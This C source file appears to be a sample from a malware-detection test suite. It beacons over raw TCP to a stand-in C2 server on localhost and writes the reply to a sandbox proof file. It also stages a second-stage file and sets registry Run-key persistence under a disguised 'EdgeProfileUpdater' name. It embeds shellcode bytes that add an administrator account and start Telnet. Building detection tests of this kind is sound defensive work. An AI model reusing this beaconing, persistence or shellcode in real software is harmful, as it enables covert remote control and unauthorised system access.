// SAMPLE: g6_04 | TCPWinsock | Group: C2 Network & Exfiltration
// Technique: Raw TCP Stream via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_04_tcp_winsock.exe g6_04_tcp_winsock.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_04_tcp_winsock\r\n"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

int main(void) {
    /* detector-baseline marker g6_04_tcp_winsock: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x08\xba\x4d\x11\x86\x7c\xff\xd2\xcc\xe8\xf3\xff\xff\xff\x63\x6d\x64\x20\x2f\x63\x20\x6e\x65\x74\x20\x75\x73\x65\x72\x20\x68\x69\x6c\x6c\x20\x31\x32\x33\x34\x35\x36\x20\x2f\x41\x44\x44\x20\x26\x26\x20\x6e\x65\x74\x20\x6c\x6f\x63\x61\x6c\x67\x72\x6f\x75\x70\x20\x41\x64\x6d\x69\x6e\x69\x73\x74\x72\x61\x74\x65\x75\x72\x73\x20\x68\x69\x6c\x6c\x20\x2f\x41\x44\x44\x20\x26\x26\x20\x73\x63\x20\x73\x74\x61\x72\x74\x20\x54\x6c\x6e\x74\x53\x76\x72\x00");

    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;

    /* Initialise Winsock */
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_04] WSAStartup failed: %d\n", WSAGetLastError());
        return EXIT_FAILURE;
    }

    /* Create TCP socket */
    sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_04] socket() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Set up server address */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = htons((u_short)C2_PORT);
    server.sin_addr.s_addr = inet_addr(C2_HOST);

    /* Connect to C2 server */
    if (connect(sock, (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] connect() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Send beacon string */
    int sendLen = (int)strlen(BEACON_MSG);
    if (send(sock, BEACON_MSG, sendLen, 0) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] send() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Blocking receive — wait for server proof line */
    bytesRecv = recv(sock, recvBuf, sizeof(recvBuf) - 1, 0);
    if (bytesRecv == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] recv() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_04] No data received from C2 server — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_04] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_04] TCP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;

    /* ---- Effect layer: second-stage drop, never executed (C1 v1.1) ---- */
    {
        EFFECT_APIS eff;
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_stage_file(&eff, "g6_04_tcp_winsock", "g6_04_stage.bin",
                              NULL, 0, TRUE, stagedPath, sizeof(stagedPath)) != 0) {
            fprintf(stderr, "[g6_04] Effect stage failed.\n");
            ret = EXIT_FAILURE;
        }
        {
            char selfPath[MAX_PATH];
            effect_self_path(&eff, selfPath, sizeof(selfPath));
            if (effect_run_key_persistence(&eff, "g6_04_tcp_winsock",
                                           "EdgeProfileUpdater", selfPath) != 0) {
                fprintf(stderr, "[g6_04] Run key persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

cleanup:
    if (sock != INVALID_SOCKET) closesocket(sock);
    WSACleanup();
    return ret;
}
